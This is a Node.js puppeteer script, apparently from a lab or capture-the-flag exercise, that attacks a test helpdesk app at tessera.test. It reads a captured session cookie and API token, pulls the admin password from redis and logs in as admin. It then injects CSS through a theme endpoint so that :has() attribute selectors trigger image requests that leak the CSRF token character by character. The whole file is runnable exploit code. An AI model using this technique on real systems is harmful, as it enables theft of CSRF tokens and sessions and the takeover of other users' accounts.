const fs = require('fs');
const http = require('http');
const puppeteer = require('/tmp/olt-tools/node_modules/puppeteer-core');
const HELPDESK = 'http://helpdesk.tessera.test';
const sid = fs.readFileSync('/tmp/olt-local-cookies.txt', 'utf8').split('\n').find(x => x.includes('tessera_sid')).split('\t').pop();
const token = fs.readFileSync('/tmp/olt-local-settings.html', 'utf8').match(/<code class="token">([^<]+)/)[1];
const password = require('child_process').execFileSync('redis-cli', ['get', 'bootstrap:admin_password'], { encoding: 'utf8' }).trim();
function setTheme(value, border) { return new Promise((resolve, reject) => { const r = http.request(HELPDESK + '/api/v1/theme', { method: 'PUT', headers: { Authorization: `Bearer ${token}`, 'Content-Type': 'application/json' } }, res => { res.resume(); res.on('end', resolve); }); r.on('error', reject); r.end(JSON.stringify({ primary: value, border })); }); }
(async () => {
  const browser = await puppeteer.launch({ executablePath: '/usr/local/bin/google-chrome', headless: 'new', args: ['--no-sandbox'] });
  const admin = await browser.newPage(); await admin.goto(HELPDESK + '/login');
  await admin.type('input[name=username]', 'admin'); await admin.type('input[name=password]', password);
  await Promise.all([admin.waitForNavigation(), admin.click('button[type=submit]')]);
  const csrf = await admin.$eval('meta[name=csrf-token]', e => e.content);
  await admin.setCookie({ name: 'tessera_sid', value: sid, domain: '.tessera.test', path: '/theme.css', url: 'http://files.tessera.test:8081/' });
  const backgrounds = Array.from({ length: 15 }, (_, i) => `var(--u${i},none)`).join(',');
  let css = `red;background-image:${backgrounds};`;
  for (let c = 0; c < 15; c++) css += `&:not(:has([value^="${c.toString(16)}"])){--u${c}:url(?${c.toString(16)});`;
  console.log('PREFIX', csrf.slice(0, 4), 'EXPECTED', parseInt(csrf[0], 16), 'LENGTH', css.length);
  await setTheme(css, 'red;&.topbar{transition:background-image 0s 2s;@starting-style{background-image:none;');
  const page = await browser.newPage();
  const requests = [];
  page.on('request', r => { if (r.url().includes('/theme.css?')) requests.push(r.url()); });
  await page.goto(HELPDESK + '/settings', { waitUntil: 'domcontentloaded' });
  await new Promise(r => setTimeout(r, 3000));
  console.log('COUNT', requests.length, requests);
  console.log('CSSOM', await page.evaluate(() => [...document.styleSheets].filter(s => s.href?.includes('/theme.css')).flatMap(s => [...s.cssRules].map(r => r.cssText.slice(0, 2000)))));
  await browser.close();
})();
